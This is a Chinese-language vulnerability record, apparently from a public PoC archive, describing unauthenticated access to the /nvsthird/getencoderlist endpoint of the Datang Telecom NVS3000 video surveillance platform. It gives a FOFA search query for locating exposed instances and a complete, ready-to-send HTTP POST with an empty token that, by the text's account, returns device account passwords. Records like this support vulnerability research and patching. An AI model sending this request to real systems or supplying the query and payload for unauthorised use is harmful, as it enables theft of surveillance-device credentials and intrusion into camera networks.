---
title: 大唐电信NVS3000综合视频监控平台getencoderlist存在未授权访问漏洞
cve: ''
severity: 中危
type: 信息泄漏
vendor: ''
product: 大唐电信NVS3000综合视频监控平台
published: '2024-07-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7446.html
biupoc_url: https://poc.biu.life/ti/MDL8JM7FRqDW8SXXMh8dFIlpMJarTfalgYXIfPOLgR-ocVUf7snZ_AhTkd4RqU8ZaY4rbBOl0htdBEZ3Gc3n9z8fSPgtfCedmcDa8vtvPKy9-BdybJN-XOAI11vsNAyChIcT8HrC69a8XF0L6ATz
references:
- https://www.ddpoc.com/DVB-2024-7446.html
---

# 大唐电信NVS3000综合视频监控平台getencoderlist存在未授权访问漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MDL8JM7FRqDW8SXXMh8dFIlpMJarTfalgYXIfPOLgR-ocVUf7snZ_AhTkd4RqU8ZaY4rbBOl0htdBEZ3Gc3n9z8fSPgtfCedmcDa8vtvPKy9-BdybJN-XOAI11vsNAyChIcT8HrC69a8XF0L6ATz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄漏
- **影响产品**：大唐电信NVS3000综合视频监控平台
- **收录日期**：2024-07-09
- **PoC 状态**：Public

## 描述

大唐电信科技股份有限公司NVS3000综合视频监控平台 /nvsthird/getencoderlist 存在未授权访问，可获取设备账号密码。

## PoC

```http
## 大唐电信NVS3000综合视频监控平台getencoderlist存在未授权访问漏洞



  大唐电信科技股份有限公司NVS3000综合视频监控平台 /nvsthird/getencoderlist 存在未授权访问，可获取设备账号密码。



## fofa



```

(body="NVS3000综合视频监控平台" && title=="综合视频监控平台") || app="大唐电信-NVS3000"

```



## poc



```

POST /nvsthird/getencoderlist HTTP/1.1

Host: {{Hostname}}

X-Requested-With: XMLHttpRequest

Content-Type: application/json

Accept-Encoding: gzip, deflate

Accept: application/json, text/javascript, */*; q=0.01

Accept-Language: zh-CN,zh;q=0.9

User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36

Content-Length: 49



{"token":"","fromindex":0,"toindex":-1}

```



![image-20240707201853106](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407072018170.png)
```

独立文件：[`pocs/2024/2024_大唐电信nvs3000综合视频监控平台getencoderlist存在未授权访问漏洞.http`](../../pocs/2024/2024_大唐电信nvs3000综合视频监控平台getencoderlist存在未授权访问漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-7446.html
